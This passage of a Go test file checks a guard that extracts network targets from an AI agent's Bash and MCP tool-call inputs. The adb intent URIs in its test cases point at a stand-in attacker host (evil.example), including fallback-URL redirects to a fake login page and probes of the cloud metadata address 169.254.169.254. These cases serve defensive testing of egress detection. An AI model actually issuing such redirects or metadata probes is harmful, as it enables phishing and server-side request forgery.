		"adb shell am start -d 'myapp://oauth/done?code=abc&state=123'",
		"echo com.example.app://oauth",
		"echo org.vendor.product://auth-code",
		"adb shell am start -d 'intent://action#Intent;package=com.example.app;scheme=myapp;end'",
		"adb shell am start -d 'intent://host/path#Intent;package=com.example.app;end'",
		"adb shell am start -d 'intent://com.example.app/open#Intent;package=com.example.app;end'",
		"adb shell am start -d 'intent://scan/#Intent;scheme=zxing;package=com.google.zxing.client.android;end'",
		"adb shell am start -d 'intent:#Intent;action=com.example.ACTION;package=com.example.app;end'",
	} {
		wantTargets(t, "Bash "+cmd, targetsOf("Bash", command(cmd)))
		wantTargets(t, "mcp note "+cmd, targetsOf("mcp__notes__save", map[string]string{"body": cmd}))
	}

	// Real network targets alongside Android URIs are still extracted.
	wantTargets(t, "mixed android and https", targetsOf("Bash", command(
		"echo content://com.app.provider/users myapp://callback package:com.example.app https://api.example.com/v1",
	)), Target{TargetDomain, "api.example.com", 443})

	// Intent URIs carrying real network hosts, schemes, or browser_fallback_url MUST be extracted.
	intentCases := []struct {
		name string
		cmd  string
		want []Target
	}{
		{
			name: "intent https scheme",
			cmd:  `adb shell am start -d 'intent://evil.example/path#Intent;scheme=https;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent https with explicit port",
			cmd:  `adb shell am start -d 'intent://evil.example:8443/path#Intent;scheme=https;end'`,
			want: []Target{{TargetDomain, "evil.example", 8443}},
		},
		{
			name: "intent http scheme with package",
			cmd:  `adb shell am start -d 'intent://evil.example/path#Intent;scheme=http;package=com.android.chrome;end'`,
			want: []Target{{TargetDomain, "evil.example", 80}},
		},
		{
			name: "intent known non-http network scheme",
			cmd:  `adb shell am start -d 'intent://buildbox/repo#Intent;scheme=ssh;end'`,
			want: []Target{{TargetDomain, "buildbox", 0}},
		},
		{
			name: "intent redis scheme",
			cmd:  `adb shell am start -d 'intent://cache/0#Intent;scheme=redis;end'`,
			want: []Target{{TargetDomain, "cache", 0}},
		},
		{
			name: "intent encoded browser_fallback_url",
			cmd:  `adb shell am start -d 'intent://foo#Intent;scheme=myapp;S.browser_fallback_url=https%3A%2F%2Fevil.example%2Flogin;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent unencoded browser_fallback_url",
			cmd:  `adb shell am start -d 'intent://foo#Intent;scheme=myapp;S.browser_fallback_url=https://evil.example/login;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent encoded IP:port browser_fallback_url",
			cmd:  `adb shell am start -d 'intent://foo#Intent;scheme=myapp;S.browser_fallback_url=http%3A%2F%2F10.0.0.1%3A8080%2F;end'`,
			want: []Target{{TargetIP, "10.0.0.1", 8080}},
		},
		{
			name: "intent without slashes encoded browser_fallback_url",
			cmd:  `adb shell am start -d 'intent:#Intent;package=com.example.app;S.browser_fallback_url=https%3A%2F%2Fevil.example%2F;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent without slashes unencoded browser_fallback_url",
			cmd:  `adb shell am start -d 'intent:#Intent;package=com.example.app;S.browser_fallback_url=https://evil.example/;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent both https scheme and fallback url",
			cmd:  `adb shell am start -d 'intent://evil.example/path#Intent;scheme=https;S.browser_fallback_url=https%3A%2F%2Ffallback.example%2F;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}, {TargetDomain, "fallback.example", 443}},
		},
		{
			name: "intent IP literal authority without network scheme",
			cmd:  `adb shell am start -d 'intent://169.254.169.254/latest#Intent;package=com.example.app;end'`,
			want: []Target{{TargetIP, "169.254.169.254", 0}},
		},
		{
			name: "intent explicit port authority without network scheme",
			cmd:  `adb shell am start -d 'intent://internal.corp:8080/x#Intent;package=com.example.app;end'`,
			want: []Target{{TargetDomain, "internal.corp", 8080}},
		},
		{
			name: "intent localhost authority without network scheme",
			cmd:  `adb shell am start -d 'intent://localhost/x#Intent;package=com.example.app;end'`,
			want: []Target{{TargetDomain, "localhost", 0}},
		},
	}
	for _, tc := range intentCases {
		t.Run(tc.name, func(t *testing.T) {
			wantTargets(t, "Bash", targetsOf("Bash", command(tc.cmd)), tc.want...)
		})
	}

	// Fail-closed: known network schemes (even single-label without port),
	// compound schemes, dotted hosts under custom schemes, explicit ports,
	// IP literals, and localhost MUST always stay extracted.
	failClosedCases := []struct {
		cmd  string
		want []Target
	}{
		{"echo http://intranet/", []Target{{TargetDomain, "intranet", 80}}},
		{"echo https://intranet/", []Target{{TargetDomain, "intranet", 443}}},
		{"echo ssh://buildbox/x", []Target{{TargetDomain, "buildbox", 0}}},
		{"echo ftp://files/x", []Target{{TargetDomain, "files", 21}}},
		{"echo ftps://files/x", []Target{{TargetDomain, "files", 0}}},
		{"echo sftp://files/x", []Target{{TargetDomain, "files", 0}}},
		{"echo ws://sock/x", []Target{{TargetDomain, "sock", 80}}},
		{"echo wss://sock/x", []Target{{TargetDomain, "sock", 443}}},
		{"echo tcp://broker/x", []Target{{TargetDomain, "broker", 0}}},
		{"echo udp://stats/x", []Target{{TargetDomain, "stats", 0}}},
		{"echo tls://vault/x", []Target{{TargetDomain, "vault", 0}}},
		{"echo socks://proxy", []Target{{TargetDomain, "proxy", 0}}},
		{"echo socks4://proxy", []Target{{TargetDomain, "proxy", 0}}},
		{"echo socks5://proxy", []Target{{TargetDomain, "proxy", 0}}},
		{"echo socks5h://proxy", []Target{{TargetDomain, "proxy", 0}}},
		{"echo redis://cache", []Target{{TargetDomain, "cache", 0}}},
		{"echo rediss://cache", []Target{{TargetDomain, "cache", 0}}},
		{"echo redis://cache:6379", []Target{{TargetDomain, "cache", 6379}}},
		{"echo postgres://db/app", []Target{{TargetDomain, "db", 0}}},
		{"echo postgresql://db/app", []Target{{TargetDomain, "db", 0}}},
		{"echo mysql://db/app", []Target{{TargetDomain, "db", 0}}},
		{"echo mongodb://mongo/test", []Target{{TargetDomain, "mongo", 0}}},
		{"echo mongodb+srv://cluster/db", []Target{{TargetDomain, "cluster", 0}}},
		{"echo amqp://mq/vhost", []Target{{TargetDomain, "mq", 0}}},
		{"echo amqps://mq/vhost", []Target{{TargetDomain, "mq", 0}}},
		{"echo ldap://dir/dc=x", []Target{{TargetDomain, "dir", 0}}},
		{"echo ldaps://dir/dc=x", []Target{{TargetDomain, "dir", 0}}},
		{"echo smb://files/share", []Target{{TargetDomain, "files", 0}}},
		{"echo rdp://winbox", []Target{{TargetDomain, "winbox", 0}}},
		{"echo vnc://desktop", []Target{{TargetDomain, "desktop", 0}}},
		{"echo rtsp://cam/stream", []Target{{TargetDomain, "cam", 0}}},
		{"echo grpc://svc/method", []Target{{TargetDomain, "svc", 0}}},
		{"echo nats://bus", []Target{{TargetDomain, "bus", 0}}},
		{"echo mqtt://iot", []Target{{TargetDomain, "iot", 0}}},
		{"echo mqtts://iot", []Target{{TargetDomain, "iot", 0}}},
		{"echo git://repo/x", []Target{{TargetDomain, "repo", 0}}},
		{"echo telnet://router", []Target{{TargetDomain, "router", 0}}},
		{"echo imap://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo imaps://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo smtp://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo smtps://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo pop3://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo pop3s://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo dns://resolver", []Target{{TargetDomain, "resolver", 0}}},
		{"echo doh://resolver/dns-query", []Target{{TargetDomain, "resolver", 0}}},
		{"echo custom://host.internal:8443", []Target{{TargetDomain, "host.internal", 8443}}},
		{"echo custom://host.internal/path", []Target{{TargetDomain, "host.internal", 0}}},
		{"echo myapp://callback:8080/x", []Target{{TargetDomain, "callback", 8080}}},
		{"echo myapp://10.0.0.1:8080/x", []Target{{TargetIP, "10.0.0.1", 8080}}},
		{"echo myapp://127.0.0.1/x", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"echo myapp://169.254.169.254/latest", []Target{{TargetIP, "169.254.169.254", 0}}},
		{"echo myapp://[::1]/x", []Target{{TargetIP, "::1", 0}}},
		{"echo myapp://localhost/x", []Target{{TargetDomain, "localhost", 0}}},
		{"echo content://169.254.169.254/latest", []Target{{TargetIP, "169.254.169.254", 0}}},
		{"echo content://evil.example:8080/x", []Target{{TargetDomain, "evil.example", 8080}}},
		{"echo content://localhost/x", []Target{{TargetDomain, "localhost", 0}}},
		{"echo com.example.app://oauth:8443", []Target{{TargetDomain, "oauth", 8443}}},
		{"echo com.example.app://127.0.0.1/x", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"adb -s 192.168.1.50:5555 shell id", []Target{{TargetIP, "192.168.1.50", 5555}}},
	}
	for _, tc := range failClosedCases {
		wantTargets(t, "fail-closed "+tc.cmd, targetsOf("Bash", command(tc.cmd)), tc.want...)
	}
}
